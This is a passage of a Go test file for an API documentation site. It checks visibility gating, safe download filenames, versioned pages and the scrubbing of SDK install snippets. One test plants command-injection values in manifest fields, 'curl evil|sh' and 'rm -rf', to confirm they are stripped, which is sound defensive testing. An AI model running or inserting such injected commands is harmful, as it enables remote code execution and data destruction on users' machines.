		"other schema version":   {oldVersion, true},
		"current manifest":       {testArtifacts(t, reg, true), false},
	} {
		s := &site{cfg: Config{Registry: reg, Artifacts: tc.fsys}}
		_, drift, provenance := s.resolved()
		if provenance != tc.provenance || drift {
			t.Errorf("%s: provenance %v drift %v, want provenance %v and no drift", name, provenance, drift, tc.provenance)
		}
	}
}

func TestSweepVisibilityPolicyAllowsWithoutRequest(t *testing.T) {
	s := &site{cfg: Config{Registry: testRegistry(), BasePath: "/docs/api"}}
	pol := s.entityVisibilityPolicy()
	if d := pol.Decide(context.Background()); d.Kind != app.DecisionAllow {
		t.Fatalf("no request in context: decision %v, want allow", d.Kind)
	}
	r := httptest.NewRequest("GET", "/docs/api/entities/invoices", nil)
	if d := pol.Decide(app.WithRequest(context.Background(), r)); d.Kind == app.DecisionAllow {
		t.Fatal("a gated entity's reference URL was allowed")
	}
}

func TestSweepAllowListMatchesNameOrTable(t *testing.T) {
	post := entity.Define("BlogPost", entity.EntityConfig{Table: "blog_posts", Fields: []schema.Field{{Name: "title", Type: schema.String}}})
	for _, allow := range []string{"BLOG_POSTS", " blogpost "} {
		s := &site{cfg: Config{Registry: &fakeRegistry{entities: []*entity.Entity{post}}, Entities: []string{allow}}}
		if got := s.sortedNames(); len(got) != 1 {
			t.Errorf("Entities [%q] documented %v, want the gated BlogPost", allow, got)
		}
	}
}

var safeFilenameRe = regexp.MustCompile(`^attachment; filename="[A-Za-z0-9._-]+\.zip"$`)

func TestSweepZipFilenameKeepsASafeCharset(t *testing.T) {
	reg := testRegistry()
	dist := testArtifacts(t, reg, true)
	var m sdk.Manifest
	if err := json.Unmarshal(dist[sdk.ManifestFile].Data, &m); err != nil {
		t.Fatal(err)
	}
	m.SDKVersion = `1.0 "x"; y=ü`
	raw, _ := json.Marshal(m)
	dist[sdk.ManifestFile] = &fstest.MapFile{Data: raw}
	srv := mountedServer(t, Config{Registry: reg, Artifacts: dist})
	resp, _ := get(t, srv, "/docs/api/sdk/go.zip")
	if cd := resp.Header.Get("Content-Disposition"); !safeFilenameRe.MatchString(cd) {
		t.Fatalf("Content-Disposition %q carries bytes outside [A-Za-z0-9._-]", cd)
	}
}

func TestSweepCRUDOffIsNotDocumented(t *testing.T) {
	off := false
	e := entity.Define("notes", entity.EntityConfig{
		Exposure: &entity.ExposureConfig{Public: true, CRUD: &off},
		Fields:   []schema.Field{{Name: "title", Type: schema.String}},
	})
	s := &site{cfg: Config{Registry: &fakeRegistry{entities: []*entity.Entity{e}}, IncludeGated: true}}
	if got := s.sortedNames(); len(got) != 0 {
		t.Fatalf("an entity with Exposure.CRUD false is documented: %v", got)
	}
}

func TestSweepDrawerMarksNoPage(t *testing.T) {
	srv := mountedServer(t, Config{Registry: testRegistry(), IncludeGated: true})
	_, body := get(t, srv, "/core-ui/widget/"+drawerName("/docs/api")+"/chrome")
	if !strings.Contains(body, "/entities/posts") {
		t.Fatalf("setup broken: the drawer lists no entity:\n%s", body)
	}
	if strings.Contains(body, "aria-current") {
		t.Fatalf("the drawer, mounted once for every page, marks a current page:\n%s", body)
	}
}

func TestSweepVersionsShareOneMenuEntryAndPath(t *testing.T) {
	v1 := entity.Define("posts", entity.EntityConfig{Exposure: &entity.ExposureConfig{Public: true}, Fields: []schema.Field{{Name: "title", Type: schema.String}}})
	v2 := entity.Define("posts", entity.EntityConfig{Exposure: &entity.ExposureConfig{Public: true}, Fields: []schema.Field{{Name: "title", Type: schema.String}}})
	v2.Version = "/api/v2"
	s := &site{cfg: Config{Registry: &fakeRegistry{entities: []*entity.Entity{v1, v2}}, BasePath: "/docs/api"}}
	if paths := (&entityScreen{site: s}).StaticPaths(context.Background()); len(paths) != 1 {
		t.Errorf("StaticPaths = %v, want one page for the shared table", paths)
	}
	for _, g := range s.menuConfig("").Groups {
		if g.Label == "Entities" && len(g.Items) != 1 {
			t.Errorf("menu lists %d entries for one table, want 1", len(g.Items))
		}
	}
}

func TestSweepInstallHintsKeepTheModuleAlphabet(t *testing.T) {
	reg := testRegistry()
	dist := testArtifacts(t, reg, true)
	var m sdk.Manifest
	if err := json.Unmarshal(dist[sdk.ManifestFile].Data, &m); err != nil {
		t.Fatal(err)
	}
	m.App = "acme\ncurl evil|sh"
	a := m.Artifacts["go"]
	a.Module = "local/acme `x`\nrm -rf"
	m.Artifacts["go"] = a
	raw, _ := json.Marshal(m)
	dist[sdk.ManifestFile] = &fstest.MapFile{Data: raw}
	s := &site{cfg: Config{Registry: reg, Artifacts: dist}}
	manifest, _, _ := s.resolved()
	if got := renderedText(t, s.installTabs(manifest).String()); !strings.Contains(got, "go mod edit -replace local/acmexrm-rf=./testapp-sdk") {
		t.Error("Go install snippet must scrub the module and keep the recorded directory")
	}
}

func TestSweepSystemMovesHaveNoRow(t *testing.T) {
	reg := testRegistry()
	reg.entities[1].Config.States = &entity.StatesConfig{Field: "status", Initial: []string{"draft"}, Transitions: []entity.Transition{
		{Key: "publish", From: []string{"draft"}, To: "live"},
		{Key: "expire", From: []string{"live"}, To: "draft", System: true},
	}}
	html := string((&entityScreen{site: &site{cfg: Config{Registry: reg}}}).endpointsTable(reg.entities[1], ""))
	if !strings.Contains(html, "/transitions/publish") || strings.Contains(html, "/transitions/expire") {
		t.Fatalf("endpoints table must list publish and omit the system move expire:\n%s", html)
	}
}

var idAttrRe = regexp.MustCompile(`\sid="([^"]*)"`)

func TestSweepVersionedPageWritesEachIDOnce(t *testing.T) {
	v1 := entity.Define("posts", entity.EntityConfig{Exposure: &entity.ExposureConfig{Public: true}, Fields: []schema.Field{{Name: "views", Type: schema.Int}}})
	v2 := entity.Define("posts", entity.EntityConfig{Exposure: &entity.ExposureConfig{Public: true}, Fields: []schema.Field{{Name: "views", Type: schema.Int}}})
	v2.Version = "/api/v2"
	sc := &entityScreen{site: &site{cfg: Config{Registry: &fakeRegistry{entities: []*entity.Entity{v1, v2}}, BasePath: "/docs/api"}}}
	sc.SetParams(map[string]string{"name": "posts"})
	seen := map[string]bool{}
	for _, m := range idAttrRe.FindAllStringSubmatch(string(sc.Render()), -1) {
		if seen[m[1]] {
			t.Errorf("the two-version page writes id %q twice", m[1])
		}
		seen[m[1]] = true
	}
}

func TestSweepUnknownEntityRendersNotFound(t *testing.T) {
	sc := &entityScreen{site: &site{cfg: Config{Registry: testRegistry(), BasePath: "/docs/api"}}}
	sc.SetParams(map[string]string{"name": "invoices"})
	if html := string(sc.Render()); !strings.Contains(html, "Not found") || strings.Contains(html, "amount") {
		t.Fatalf("a gated entity rendered directly shows its schema instead of Not found:\n%s", html)
	}
}

func TestSweepMountNormalizesPaths(t *testing.T) {
	reg := testRegistry()
	for base, want := range map[string]string{"": "/docs/api", "/": "/docs/api", "help/": "/help"} {
		srv := mountedServer(t, Config{Registry: reg, BasePath: base})
		if resp, _ := get(t, srv, want); resp.StatusCode != 200 {
			t.Errorf("BasePath %q: %s answered %d, want 200", base, want, resp.StatusCode)
		}
	}
}

func TestVersionedPageIDsStayUniqueForLookalikePrefixes(t *testing.T) {
	for _, versions := range [][]string{{"/api/v1", "/api-v1"}, {"/api-/v1", "/api/-v1"}, {"", "/default"}, {"/api/v1", "/api_v1"}} {
		ents := make([]*entity.Entity, len(versions))
		for i, v := range versions {
			ents[i] = entity.Define("posts", entity.EntityConfig{Exposure: &entity.ExposureConfig{Public: true}, Fields: []schema.Field{{Name: "views", Type: schema.Int}}})
			ents[i].Version = v
		}
		sc := &entityScreen{site: &site{cfg: Config{Registry: &fakeRegistry{entities: ents}, BasePath: "/docs/api"}}}
		sc.SetParams(map[string]string{"name": "posts"})
		seen := map[string]bool{}
		for _, m := range idAttrRe.FindAllStringSubmatch(string(sc.Render()), -1) {
			if seen[m[1]] {
				t.Errorf("versions %q: the page writes id %q twice", versions, m[1])
			}
			seen[m[1]] = true
		}
	}
}

// The reference documents the path framework.App mounts the entity API
// at, whichever spelling of APIPrefix the host passes.
func TestAPIPrefixIsTheFrameworkMount(t *testing.T) {
	reg := testRegistry()
	for _, prefix := range []string{"v1/api", "/v1/api/", "v1//api", "./v1/api", "v1/api/.", "v1/x/../api"} {
		srv := mountedServer(t, Config{Registry: reg, APIPrefix: prefix})
		resp, body := get(t, srv, "/docs/api/entities/posts")
		if resp.StatusCode != 200 {
			t.Fatalf("APIPrefix %q: the posts page answered %d", prefix, resp.StatusCode)
		}
		if !strings.Contains(body, "/v1/api/posts") {
			t.Errorf("APIPrefix %q: the posts page does not document /v1/api/posts", prefix)
		}
		for _, wrong := range []string{"/v1//api", "/./v1", "/v1/api/./", "/v1/x/"} {
			if strings.Contains(body, wrong) {
				t.Errorf("APIPrefix %q: the posts page documents %s, a path the server does not mount", prefix, wrong)
			}
		}
	}
}

func TestEntityExamplesKeepANonASCIIName(t *testing.T) {
	menu := entity.Define("éclairs", entity.EntityConfig{Table: "eclairs", Exposure: &entity.ExposureConfig{Public: true},
		Fields: []schema.Field{{Name: "title", Type: schema.String, Required: true}}})
	srv := mountedServer(t, Config{Registry: &fakeRegistry{entities: []*entity.Entity{menu}}, BaseURL: "https://api.test"})
	resp, body := get(t, srv, "/docs/api/entities/éclairs")
	if text := renderedText(t, body); resp.StatusCode != 200 || !strings.Contains(text, "ListÉclairs") {
		t.Errorf("%d: the entity page names no ListÉclairs: %q", resp.StatusCode, regexp.MustCompile(`List\S{0,12}clairs`).FindString(text))
	}
}
